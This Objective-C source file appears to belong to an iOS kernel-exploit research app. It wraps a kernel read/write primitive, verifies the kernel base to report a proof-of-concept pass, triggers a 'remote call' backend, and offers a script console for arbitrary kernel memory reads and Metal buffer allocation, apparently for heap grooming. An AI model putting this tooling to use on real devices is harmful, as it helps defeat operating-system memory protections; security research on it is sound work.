#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#import <dispatch/dispatch.h>
#include <sys/sysctl.h>
#import <Metal/Metal.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (KRW script console)

// One binary, many experiments: the ROOT button executes the script typed in
// the editor (see content_view.swift). Every line is one command; `@addr`
// means addr + kernel slide.
//
//   note <text>            echo text
//   slide                  print slide and kernel base
//   set <name> <addr> [off]  read qword at addr+off into variable $name
//   q <addr>               read one 64-bit word
//   r <addr> <len>         hex dump (len <= 0x800)
//   s <addr> <len>         ascii dump (len <= 0x80)
//   hop <addr> <n>         for n qwords: if value looks like 0xfffffff...,
//                          print it and hex dump 0x40 bytes there
//   ma <count> <size>      Metal: allocate and keep count buffers of size bytes
//   mf                     Metal: release every kept buffer
//   sleep <ms>             wait (ms <= 10000)
//
// Address tokens: 0x... absolute, @0x... adds the kernel slide, $name is a
// variable stored by `set`. Reads only. No kernel writes.

static NSMutableArray* gRootMetalBuffers;
static id<MTLDevice> gRootMetalDevice;

static uint64_t RootReadK64(uint64_t address) {
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return 0;
    return value;
}

static void RootEmitHex(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t length) {
    uint8_t bytes[0x40];
    for (size_t off = 0; off < length; off += sizeof(bytes)) {
        size_t chunk = length - off;
        if (chunk > sizeof(bytes)) chunk = sizeof(bytes);
        if (krw_kreadbuf(address + off, bytes, chunk) != KRWStatusOK) {
            emit([NSString stringWithFormat:@"%@+%#zx unreadable at %#llx", tag, off, address + off]);
            return;
        }
        NSMutableString* line = [NSMutableString stringWithFormat:@"%@+%#zx:", tag, off];
        for (size_t i = 0; i < chunk; ++i) {
            [line appendFormat:@"%@%02x", (i % 8 == 0) ? @" " : @"", bytes[i]];
        }
        emit(line);
    }
}

static void RootEmitAscii(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t length) {
    uint8_t bytes[0x80];
    if (length > sizeof(bytes)) length = sizeof(bytes);
    if (krw_kreadbuf(address, bytes, length) != KRWStatusOK) {
        emit([NSString stringWithFormat:@"%@ unreadable at %#llx", tag, address]);
        return;
    }
    NSMutableString* line = [NSMutableString stringWithFormat:@"%@ %#llx: ", tag, address];
    for (size_t i = 0; i < length; ++i) {
        uint8_t c = bytes[i];
        [line appendFormat:@"%c", (c >= 0x20 && c < 0x7f) ? (char)c : '.'];
    }
    emit(line);
}

static void RootPeekPointers(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t qwords) {
    for (size_t i = 0; i < qwords; ++i) {
        uint64_t value = RootReadK64(address + i * 8);
        if ((value >> 40) != 0xffffffULL) continue;   // 0xfffffff... kernel VA only
        emit([NSString stringWithFormat:@"%@[%zu] ptr=%#llx", tag, i, value]);
        RootEmitHex(emit, [NSString stringWithFormat:@"%@_%zu", tag, i], value, 0x40);
    }
}

static NSMutableDictionary<NSString*, NSNumber*>* gRootVars;

// Address tokens: 0x... is absolute; @0x... adds the kernel slide;
// $name is a value previously stored with `set`.
static BOOL RootParseU64(NSString* token, uint64_t slide, uint64_t* out) {
    if (token.length == 0) return NO;
    const char* s = token.UTF8String;
    if (s[0] == '$') {
        NSNumber* stored = gRootVars[[token substringFromIndex:1].lowercaseString];
        if (!stored) return NO;
        *out = stored.unsignedLongLongValue;
        return YES;
    }
    uint64_t extra = 0;
    if (s[0] == '@') { extra = slide; s++; }
    if (s[0] == 0) return NO;
    char* end = NULL;
    unsigned long long v = strtoull(s, &end, 0);
    if (end == s || *end != 0) return NO;
    *out = (uint64_t)v + extra;
    return YES;
}

static void RootExecLine(NSString* rawLine, uint64_t slide, void (^emit)(NSString*)) {
    NSString* line = [rawLine stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (line.length == 0 || [line hasPrefix:@"#"] || [line hasPrefix:@"//"]) return;
    if ([line hasPrefix:@"note "]) {
        emit([line substringFromIndex:5]);
        return;
    }
    NSArray<NSString*>* parts = [line componentsSeparatedByCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
    NSMutableArray<NSString*>* toks = [NSMutableArray array];
    for (NSString* p in parts) if (p.length) [toks addObject:p];
    if (toks.count == 0) return;
    NSString* cmd = toks[0].lowercaseString;

    if ([cmd isEqualToString:@"slide"]) {
        KRWInfo info = krw_info();
        emit([NSString stringWithFormat:@"slide=%#llx kernelBase=%#llx", info.kernelSlide, info.kernelBase]);
    } else if ([cmd isEqualToString:@"q"] && toks.count >= 2) {
        uint64_t addr = 0;
        if (!RootParseU64(toks[1], slide, &addr)) { emit([NSString stringWithFormat:@"bad address: %@", toks[1]]); return; }
        uint64_t value = 0;
        if (krw_kreadbuf(addr, &value, sizeof(value)) != KRWStatusOK) {
            emit([NSString stringWithFormat:@"q %#llx unreadable", addr]);
            return;
        }
        emit([NSString stringWithFormat:@"q %#llx = %#llx", addr, value]);
    } else if ([cmd isEqualToString:@"r"] && toks.count >= 3) {
        uint64_t addr = 0, len = 0;
        if (!RootParseU64(toks[1], slide, &addr) || !RootParseU64(toks[2], 0, &len) || len == 0 || len > 0x800) {
            emit(@"usage: r <addr> <len<=0x800>");
            return;
        }
        emit([NSString stringWithFormat:@"r %#llx len=%#llx", addr, len]);
        RootEmitHex(emit, @"r", addr, (size_t)len);
    } else if ([cmd isEqualToString:@"s"] && toks.count >= 3) {
        uint64_t addr = 0, len = 0;
        if (!RootParseU64(toks[1], slide, &addr) || !RootParseU64(toks[2], 0, &len) || len == 0 || len > 0x80) {
            emit(@"usage: s <addr> <len<=0x80>");
            return;
        }
        RootEmitAscii(emit, @"s", addr, (size_t)len);
    } else if ([cmd isEqualToString:@"hop"] && toks.count >= 3) {
        uint64_t addr = 0, n = 0;
        if (!RootParseU64(toks[1], slide, &addr) || !RootParseU64(toks[2], 0, &n) || n == 0 || n > 64) {
            emit(@"usage: hop <addr> <n<=64>");
            return;
        }
        RootPeekPointers(emit, @"hop", addr, (size_t)n);
    } else if ([cmd isEqualToString:@"ma"] && toks.count >= 3) {
        uint64_t count = 0, size = 0;
        if (!RootParseU64(toks[1], 0, &count) || !RootParseU64(toks[2], 0, &size) || count == 0 || count > 256 || size == 0 || size > (16ULL << 20)) {
            emit(@"usage: ma <count<=256> <size<=16MB>");
            return;
        }
        if (!gRootMetalDevice) gRootMetalDevice = MTLCreateSystemDefaultDevice();
        if (!gRootMetalDevice) { emit(@"no metal device"); return; }
        if (!gRootMetalBuffers) gRootMetalBuffers = [NSMutableArray array];
        for (uint64_t i = 0; i < count; ++i) {
            id<MTLBuffer> buffer = [gRootMetalDevice newBufferWithLength:(NSUInteger)size options:MTLResourceStorageModeShared];
            if (buffer) [gRootMetalBuffers addObject:buffer];
        }
        emit([NSString stringWithFormat:@"metal alloc %llu x %llu bytes, live=%lu", count, size, (unsigned long)gRootMetalBuffers.count]);
    } else if ([cmd isEqualToString:@"mf"]) {
        NSUInteger n = gRootMetalBuffers.count;
        [gRootMetalBuffers removeAllObjects];
        emit([NSString stringWithFormat:@"metal freed %lu buffers", (unsigned long)n]);
    } else if ([cmd isEqualToString:@"set"] && toks.count >= 3) {
        uint64_t addr = 0, off = 0;
        if (!RootParseU64(toks[2], slide, &addr)) { emit(@"usage: set <name> <addr> [off]"); return; }
        if (toks.count >= 4 && !RootParseU64(toks[3], 0, &off)) { emit(@"bad offset"); return; }
        uint64_t value = 0;
        if (krw_kreadbuf(addr + off, &value, sizeof(value)) != KRWStatusOK) {
            emit([NSString stringWithFormat:@"set %@ unreadable at %#llx", toks[1], addr + off]);
            return;
        }
        if (!gRootVars) gRootVars = [NSMutableDictionary dictionary];
        NSString* name = toks[1].lowercaseString;
        gRootVars[name] = @(value);
        emit([NSString stringWithFormat:@"set %@ = %#llx (from %#llx)", name, value, addr + off]);
    } else if ([cmd isEqualToString:@"sleep"] && toks.count >= 2) {
        uint64_t ms = 0;
        if (!RootParseU64(toks[1], 0, &ms) || ms > 10000) { emit(@"usage: sleep <ms<=10000>"); return; }
        usleep((useconds_t)(ms * 1000));
    } else {
        emit([NSString stringWithFormat:@"unknown: %@", line]);
    }
}

void RootRunScript(NSString* script, void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    NSString* text = [script copy];
    if (text.length == 0) text = @"q @0xfffffff00ad6a528\nq @0xfffffff00ad6a530\n";
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      NSString* build = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CFBundleVersion"] ?: @"?";
      emit([NSString stringWithFormat:@"start: KRW console build %@", build]);
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      emit([NSString stringWithFormat:@"slide=%#llx kernelBase=%#llx", slide, info.kernelBase]);
      NSArray<NSString*>* lines = [text componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]];
      emit([NSString stringWithFormat:@"script lines=%lu", (unsigned long)lines.count]);
      for (NSString* line in lines) RootExecLine(line, slide, emit);
      if (gRootMetalBuffers.count) {
          [gRootMetalBuffers removeAllObjects];
          emit(@"metal buffers auto-freed at end");
      }
      krw_deinit();
      finish(YES);
    });
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    RootRunScript(nil, log, completion);
}
